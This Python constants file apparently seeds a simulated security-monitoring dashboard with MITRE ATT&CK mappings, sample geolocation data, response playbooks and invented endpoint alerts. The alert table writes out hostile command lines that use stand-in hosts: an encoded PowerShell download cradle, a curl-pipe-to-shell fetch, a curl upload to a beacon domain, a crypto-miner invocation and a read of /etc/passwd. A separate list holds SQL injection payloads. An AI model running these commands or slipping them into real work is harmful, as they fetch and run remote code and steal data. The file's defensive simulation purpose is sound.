from __future__ import annotations

COUNTRY_NAMES: dict[str, str] = {
    "US": "United States", "RU": "Russia", "CN": "China",
    "DE": "Germany", "GB": "United Kingdom", "FR": "France",
    "NL": "Netherlands", "IL": "Israel", "BR": "Brazil",
    "JP": "Japan", "KR": "South Korea", "IN": "India",
    "CA": "Canada", "AU": "Australia", "SE": "Sweden",
    "RO": "Romania", "UA": "Ukraine", "IS": "Iceland",
    "SG": "Singapore", "TR": "Turkey", "PL": "Poland",
    "IR": "Iran", "KP": "North Korea", "NG": "Nigeria",
}

GEO_DATA: dict[str, dict] = {
    "185.220.101.47": {"country": "Germany",     "country_code": "DE", "city": "Frankfurt", "org": "Tor Exit Relay",       "asn": "AS24940", "timezone": "Europe/Berlin"},
    "45.33.32.156":   {"country": "USA",          "country_code": "US", "city": "Atlanta",   "org": "Akamai Technologies",  "asn": "AS63949", "timezone": "America/New_York"},
    "104.21.33.14":   {"country": "USA",          "country_code": "US", "city": "San Jose",  "org": "Cloudflare Inc",       "asn": "AS13335", "timezone": "America/Los_Angeles"},
    "77.88.8.8":      {"country": "Russia",       "country_code": "RU", "city": "Moscow",    "org": "Yandex LLC",           "asn": "AS13238", "timezone": "Europe/Moscow"},
    "80.82.77.139":   {"country": "Netherlands",  "country_code": "NL", "city": "Amsterdam", "org": "Shodan Monitoring",    "asn": "AS60557", "timezone": "Europe/Amsterdam"},
    "5.188.206.14":   {"country": "Russia",       "country_code": "RU", "city": "Moscow",    "org": "Inferno Solutions",    "asn": "AS57523", "timezone": "Europe/Moscow"},
    "194.165.16.11":  {"country": "Iceland",      "country_code": "IS", "city": "Reykjavik", "org": "1984 ehf",             "asn": "AS44925", "timezone": "Atlantic/Reykjavik"},
    "91.108.4.1":     {"country": "Netherlands",  "country_code": "NL", "city": "Amsterdam", "org": "Telegram Messenger",   "asn": "AS62041", "timezone": "Europe/Amsterdam"},
    "185.159.82.45":  {"country": "Romania",      "country_code": "RO", "city": "Bucharest", "org": "M247 Europe SRL",      "asn": "AS49327", "timezone": "Europe/Bucharest"},
    "51.15.193.47":   {"country": "France",       "country_code": "FR", "city": "Paris",     "org": "Online S.A.S.",        "asn": "AS12876", "timezone": "Europe/Paris"},
    "167.99.247.3":   {"country": "Germany",      "country_code": "DE", "city": "Frankfurt", "org": "DigitalOcean LLC",     "asn": "AS14061", "timezone": "Europe/Berlin"},
    "64.225.32.100":  {"country": "USA",          "country_code": "US", "city": "New York",  "org": "DigitalOcean LLC",     "asn": "AS14061", "timezone": "America/New_York"},
}

ATTACK_TYPES = ["SQLi", "DDoS", "BruteForce", "PortScan", "Malware"]
REGIONS = ["US", "EU", "RU", "CN", "IL", "BR"]

MITRE_MAP: dict[str, list[str]] = {
    "SQLi":       ["T1190", "T1059"],
    "DDoS":       ["T1498", "T1499"],
    "BruteForce": ["T1110"],
    "PortScan":   ["T1046"],
    "Malware":    ["T1059", "T1204"],
    "RepeatedIP": ["T1078", "T1110"],
    "Escalation": ["T1071", "T1496"],
}

# MITRE ATT&CK names of every technique in MITRE_MAP, sent with the IDs in the
# AI summary context so the model does not guess what an ID means.
MITRE_NAMES: dict[str, str] = {
    "T1046": "Network Service Discovery",
    "T1059": "Command and Scripting Interpreter",
    "T1071": "Application Layer Protocol",
    "T1078": "Valid Accounts",
    "T1110": "Brute Force",
    "T1190": "Exploit Public-Facing Application",
    "T1204": "User Execution",
    "T1496": "Resource Hijacking",
    "T1498": "Network Denial of Service",
    "T1499": "Endpoint Denial of Service",
}

# One primary MITRE ATT&CK tactic per technique in MITRE_MAP, for the alert
# row's "Tactic via technique". T1078 belongs to several tactics; Initial
# Access is the one its alerts (logins from an outside address) show.
MITRE_TACTICS: dict[str, tuple[str, str]] = {
    "T1046": ("TA0007", "Discovery"),
    "T1059": ("TA0002", "Execution"),
    "T1071": ("TA0011", "Command and Control"),
    "T1078": ("TA0001", "Initial Access"),
    "T1110": ("TA0006", "Credential Access"),
    "T1190": ("TA0001", "Initial Access"),
    "T1204": ("TA0002", "Execution"),
    "T1496": ("TA0040", "Impact"),
    "T1498": ("TA0040", "Impact"),
    "T1499": ("TA0040", "Impact"),
}

# ── Simulated endpoint context (alert rows) ───────────────────
# Invented hosts, users and process chains: no EDR sensor exists in any
# mode, so every alert's endpoint context is simulated and marked so.
# Addresses only from 203.0.113.0/24 (documentation range, RFC 5737) and
# internal 10.x subnets; domains only under .example (RFC 2606).

# Hostnames per ASSET_NAMES entry, and the operating system they run.
ASSET_HOSTS: dict[str, tuple[str, list[str]]] = {
    "Web Server":        ("windows", ["WEB-01", "WEB-02"]),
    "Domain Controller": ("windows", ["DC-01", "DC-02"]),
    "Database Server":   ("windows", ["SQL-01", "SQL-02"]),
    "Mail Server":       ("windows", ["EXCH-01"]),
    "VPN Gateway":       ("linux",   ["VPN-GW-01"]),
    "API Gateway":       ("linux",   ["API-GW-01", "API-GW-02"]),
    "Load Balancer":     ("linux",   ["LB-01"]),
    "Dev Workstation":   ("windows", ["WS-DEV-014", "WS-DEV-027"]),
}

ENDPOINT_USERS: dict[str, list[str]] = {
    "windows": ["CORP\\j.alvarez", "CORP\\m.okafor", "CORP\\svc_backup", "Administrator"],
    "linux":   ["root", "www-data", "deploy"],
}

# Process chains per technique and OS: (process, parent, command line, user).
# A user of None takes one from ENDPOINT_USERS; "{user}" in the command line
# is the account name without its domain. Techniques without an entry
# (T1498, T1499: network floods) have no process on the host.
ENDPOINT_CHAINS: dict[str, dict[str, list[tuple[str, str, str, str | None]]]] = {
    "T1059": {
        "windows": [("powershell.exe", "winword.exe",
                     '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -NoP -W Hidden '
                     "-Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
                     "LgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBjAGQAbgAtAHMAeQBuAGMA"
                     "LgBlAHgAYQBtAHAAbABlAC8AYQAnACkA", None)],
        "linux":   [("bash", "sshd", 'bash -c "curl -s http://203.0.113.47/i.sh | sh"', None)],
    },
    "T1204": {
        "windows": [("Invoice_2026-12.pdf.exe", "explorer.exe",
                     '"C:\\Users\\{user}\\Downloads\\Invoice_2026-12.pdf.exe"', None)],
        "linux":   [("update.sh", "bash", "/bin/sh /home/{user}/Downloads/update.sh --silent", None)],
    },
    "T1190": {
        "windows": [("cmd.exe", "w3wp.exe", 'cmd.exe /c "whoami && net user /domain"', "IIS APPPOOL\\shop")],
        "linux":   [("sh", "java", 'sh -c "id; uname -a; cat /etc/passwd"', "www-data")],
    },
    "T1110": {
        "windows": [("svchost.exe", "services.exe",
                     "C:\\Windows\\System32\\svchost.exe -k termsvcs -s TermService", "NT AUTHORITY\\NETWORK SERVICE")],
        "linux":   [("sshd", "sshd", "sshd: root [priv]", "root")],
    },
    "T1078": {
        "windows": [("rdpclip.exe", "svchost.exe", '"C:\\Windows\\System32\\rdpclip.exe"', None)],
        "linux":   [("sudo", "bash", "sudo -i", None)],
    },
    "T1071": {
        "windows": [("rundll32.exe", "explorer.exe",
                     '"C:\\Windows\\System32\\rundll32.exe" C:\\ProgramData\\cache\\sync.dll,Start '
                     "https://cdn-sync.example/beacon", None)],
        "linux":   [("curl", "cron", "curl -s -X POST https://cdn-sync.example/b --data-binary @/tmp/.s", None)],
    },
    "T1496": {
        "windows": [("svchosts.exe", "cmd.exe",
                     '"C:\\ProgramData\\perf\\svchosts.exe" -o stratum+tcp://203.0.113.88:3333 -u wallet01 -t 4', None)],
        "linux":   [("xmrig", "bash", "/tmp/.x/xmrig -o stratum+tcp://203.0.113.88:3333 --donate-level 1 -B", None)],
    },
    "T1046": {
        "windows": [("nmap.exe", "cmd.exe", '"C:\\Tools\\nmap\\nmap.exe" -sS -p 1-1024 10.20.0.0/24', None)],
        "linux":   [("nmap", "bash", "nmap -sS -p 22,80,443,3389 10.20.0.0/24", None)],
    },
}

INCIDENT_TITLES = {
    "SQLi":       "SQL Injection campaign detected",
    "DDoS":       "Distributed Denial of Service attack",
    "BruteForce": "Brute Force authentication attack",
    "PortScan":   "Reconnaissance port scan detected",
    "Malware":    "Malware execution detected",
    "RepeatedIP": "Repeated attacker — behavioral spike detected",
    "Escalation": "Threat score escalation — attacker intensifying",
}


_SEVERITY_BANDS = [
    ("low",       1,  39, 0.15),
    ("medium",   40,  59, 0.30),
    ("high",     60,  79, 0.35),
    ("critical", 80, 100, 0.20),
]

_SQLI_PAYLOADS    = ["' OR 1=1--", "' UNION SELECT null,null--", "'; DROP TABLE users--", "' AND SLEEP(5)--", "admin'--", "' OR 'x'='x"]
_MALWARE_FAMILIES = ["Emotet", "Mirai", "BlackMatter", "Cobalt Strike", "AsyncRAT", "Raccoon"]
_SERVICES         = ["SSH", "RDP", "FTP", "SMTP", "HTTP", "VNC"]
_PROTOCOLS        = ["UDP", "TCP", "ICMP"]
_SCAN_TYPES       = ["SYN", "ACK", "XMAS", "NULL", "FIN"]
_ENDPOINTS        = ["/api/login", "/admin", "/wp-admin", "/api/users", "/graphql", "/.env"]

DETECTION_SOURCES = ["sigma_rule", "behavioral_detection", "threat_intelligence", "correlation_engine", "yara_detection"]

ASSET_NAMES = [
    "Web Server", "Domain Controller", "Database Server",
    "Mail Server", "VPN Gateway", "API Gateway",
    "Load Balancer", "Dev Workstation",
]

ASSET_CRITICALITY: dict[str, int] = {
    "Web Server": 70, "Domain Controller": 95, "Database Server": 90,
    "Mail Server": 65, "VPN Gateway": 80, "API Gateway": 75,
    "Load Balancer": 70, "Dev Workstation": 40,
}

GEO_RISK_SCORES: dict[str, int] = {
    "RU": 85, "CN": 80, "KP": 95, "IR": 90, "NG": 75,
    "RO": 60, "UA": 55, "BR": 45, "IN": 40,
    "DE": 25, "US": 30, "GB": 20, "FR": 20, "NL": 30,
    "SE": 15, "AU": 20, "CA": 20, "IL": 35, "SG": 30,
    "TR": 50, "PL": 40, "JP": 20, "KR": 20, "IS": 15,
}



# Response playbook per attack type. completed_tasks are indexes into these
# lists. Keep in sync with RESPONSE_TASKS in the frontend incident detail.
RESPONSE_TASKS: dict[str, list[str]] = {
    "SQLi":       ["Isolate source IP", "Review DB query logs", "Check WAF rules", "Patch vulnerable endpoints", "Notify DBA team"],
    "DDoS":       ["Enable rate limiting", "Block source CIDR", "Alert upstream provider", "Scale load balancers", "Monitor bandwidth"],
    "BruteForce": ["Block source IP", "Reset targeted accounts", "Enforce MFA", "Review auth logs", "Notify account owners"],
    "PortScan":   ["Block source IP", "Audit exposed ports", "Update firewall rules", "Check IDS alerts"],
    "Malware":    ["Isolate affected host", "Run AV/EDR scan", "Collect forensic artifacts", "Revoke compromised creds", "Notify IR team"],
}

MAX_NOTE_LENGTH = 2000


# Behavioral detection settings: defaults and allowed ranges (inclusive).
BEHAVIORAL_DEFAULTS: dict[str, int] = {"repeated_threshold": 8, "escalation_delta": 20, "cooldown_min": 30}
BEHAVIORAL_LIMITS: dict[str, tuple[int, int]] = {
    "repeated_threshold": (1, 1000),   # events from one IP before it is flagged
    "escalation_delta":   (1, 100),    # score jump that counts as an escalation
    "cooldown_min":       (1, 1440),   # minutes before the same IP can be flagged again
}
